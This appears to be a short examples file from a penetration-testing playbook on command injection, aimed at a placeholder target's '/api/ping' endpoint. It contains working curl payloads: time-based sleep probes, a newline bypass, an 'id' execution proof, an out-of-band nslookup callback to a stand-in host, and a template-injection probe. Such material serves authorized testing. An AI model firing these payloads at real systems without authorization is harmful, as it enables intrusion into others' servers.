# command-injection — Examples

Target `app.target.com` in scope. Suspect param: `host` on `/api/ping`.

## Example 1 — Time-based detection

```bash
D=target.com
B="https://app.$D/api/ping"

curl -s -o /dev/null -w 'baseline: %{time_total}s\n' "$B?host=example.com"
curl -s -o /dev/null -w 'semi:     %{time_total}s\n' "$B?host=example.com; sleep 5"
curl -s -o /dev/null -w 'newline:  %{time_total}s\n' --data-urlencode "host=example.com%0asleep 5" "$B"
# OOB: curl -s "$B?host=example.com; nslookup abc123.oob.example"
```

## Example 2 — Read-only proof + SSTI probe

```bash
curl -s "$B?host=example.com; id" | head -5
curl -s "$B?host=example.com%0aid" | head -5

# SSTI probe on a template-ish param (e.g. email template name)
curl -s "https://app.$D/render?tpl={{7*7}}" | grep -o '49' && echo "SSTI confirmed"
```

## Example 3 — Lead entry

```json
{ "endpoint": "https://app.target.com/api/ping?host=", "param": "host",
  "sink": "os", "detection": "time", "proof": "sleep 5 -> 5.03s vs 0.08s baseline; 'id' reflected via newline bypass",
  "severity_hint": "critical" }
```

Log to `cmdi-leads.json` + `notes/session-<date>.md`.
